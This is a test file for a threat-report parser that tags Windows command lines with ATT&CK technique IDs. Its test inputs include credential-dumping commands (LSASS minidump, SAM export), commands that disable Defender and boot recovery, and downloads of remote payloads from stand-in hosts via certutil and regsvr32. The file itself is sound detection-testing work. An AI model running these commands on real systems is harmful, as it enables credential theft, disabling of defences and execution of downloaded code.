"""Tests for the extractor rules added after the real CISA report runs (2026-12-12),
and a regression check on both real-report keys.

The real-key scores here are development scores: both keys were used to find the
rules below after their first (clean) run. The clean first-run numbers are in
docs/FYP2_PROGRESS.md.
"""
import os
import sys

import pytest

REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, REPO)
sys.path.insert(0, os.path.join(REPO, "tools"))

from reports.report_parser import extract_all  # noqa: E402
import eval_real_reports  # noqa: E402


def techs(text):
    return {f["technique"] for f in extract_all(text) if f["method"] == "program"}


@pytest.mark.parametrize("line, want, not_want", [
    ("The actor ran net user to list accounts", set(), {"T1136.001", "T1489"}),
    ("They ran net user backup P@ss1 /add on the host", {"T1136.001"}, set()),
    ("They ran net user backup P@ss1 /add /domain on the DC", set(), {"T1136.001"}),
    ("net localgroup \"Remote Desktop Users\" bob /add", set(), {"T1136.001"}),
    ("net.exe user admin Pass1 /domain", set(), {"T1489", "T1136.001"}),
    ("net stop \"Sophos Agent\"", {"T1489"}, set()),
    ("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v up /d c:\\x.exe", {"T1547.001"}, {"T1112"}),
    ("reg add HKLM\\System\\CurrentControlSet\\Control\\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 0",
     {"T1112"}, {"T1547.001"}),
    ("reg save hklm\\sam ss.dat", {"T1003.002"}, {"T1547.001"}),
    ("rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\temp\\l.dmp full", {"T1003.001"}, set()),
    ("mstsc.exe /v:10.1.1.1", set(), {"T1563.002"}),
    ("mstsc.exe /v:10.1.1.1 /shadow:2 /noconsentprompt", {"T1563.002"}, set()),
    ("net use \\\\10.1.1.5\\C$ /user:admin pw", {"T1021.002"}, set()),
    ("net use \\\\127.0.0.1\\IPC$ /y /d", set(), {"T1021.002"}),
    ("netsh.exe advfirewall firewall add rule name=rdp dir=in", set(), {"T1546.007", "T1090"}),
    ("netsh add helper C:\\temp\\h.dll", {"T1546.007"}, set()),
    ("netsh interface portproxy add v4tov4 listenport=9 connectaddress=10.0.0.1", {"T1090"}, set()),
    # Real CAPE report commands (Avast-CTU), 2026-12-12
    ("\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\"", set(), {"T1176.001"}),
    ("chrome.exe --load-extension=C:\\temp\\ext", {"T1176.001"}, set()),
    ("\"C:\\Program Files\\Mozilla Firefox\\Firefox.exe\"", set(), {"T1185"}),
    ("firefox.exe -start-debugger-server 6000", {"T1185"}, set()),
    ("taskkill  /f /im Rar.exe", set(), {"T1560.001"}),
    ("\"Rar.exe\"  e -p555 privat.rar", set(), {"T1560.001"}),
    ("C:\\Users\\comp\\AppData\\Local\\Temp\\rar.exe", set(), {"T1560.001"}),
    ("rar.exe a -hpX out.rar C:\\docs", {"T1560.001"}, set()),
    ("C:\\Windows\\system32\\cmd.exe /c sc stop WinDefend", {"T1489"}, set()),
    ("sc query WinDefend", set(), {"T1489"}),
    ("\"C:\\Users\\comp\\difx64\\forfiles.exe\" /sc  minute /mo 1 /F", set(), {"T1059"}),
    ("\"C:\\Users\\comp\\AppData\\Roaming\\RtkAudioService64\\bcdedit.exe\" /sc  minute /mo 1 /F", set(), {"T1490"}),
    ("C:\\Windows\\System32\\bcdedit.exe /set {default} recoveryenabled no", {"T1490"}, set()),
    ("schtasks /create /tn certutil /tr \"C:\\Users\\comp\\a.exe\" /sc minute", {"T1053.005"}, {"T1105"}),
    ("certutil  -decode abc.exe out.exe", set(), {"T1105"}),
    ("certutil.exe -urlcache -split -f http://x.example/a.exe a.exe", {"T1105"}, set()),
    ("\"C:\\Windows\\system32\\rundll32.exe\" \"C:\\Windows\\syswow64\\WININET.dll\",DispatchAPICall 1", set(), {"T1218.011"}),
    ("rundll32.exe Shell32.dll,Control_RunDLL /", set(), {"T1218.011"}),
    ("\"C:\\Users\\comp\\AppData\\Local\\Temp\\rundll32.exe\"", set(), {"T1218.011"}),
    ("rundll32.exe C:\\Users\\Public\\x.dll,Start", {"T1218.011"}, set()),
    ("\"C:\\Windows\\System32\\regsvr32.exe\"", set(), {"T1218.010"}),
    ("regsvr32.exe /s \"C:\\Users\\comp\\AppData\\Local\\Temp\\ext64.dll\"", {"T1218.010"}, set()),
    ("C:\\Tools\\procdump.exe -ma lsass.exe out.dmp", {"T1003.001"}, set()),
    ("regsvr32 /s /n /u /i:https://cdn.example.net/a.sct scrobj.dll", {"T1218.010"}, set()),
])
def test_argument_rules(line, want, not_want):
    got = techs(line)
    assert want <= got, got
    assert not (not_want & got), got


@pytest.mark.parametrize("key", ["report_real", "report_real_2"])
def test_real_keys_regression(key):
    r = eval_real_reports.evaluate(os.path.join(REPO, "data", key))
    assert r["recall"] == 1.0 and r["false_pos"] == 0


def test_changed_pdf_is_refused(tmp_path):
    import json
    import shutil
    src = os.path.join(REPO, "data", "report_real")
    for f in os.listdir(src):
        shutil.copy(os.path.join(src, f), tmp_path / f)
    (tmp_path / "aa25-071a_medusa.pdf").write_bytes(b"%PDF-1.4 changed")
    with pytest.raises(ValueError):
        eval_real_reports.evaluate(tmp_path)
    assert json.loads((tmp_path / "answers.json").read_text(encoding="utf-8"))["reports"]
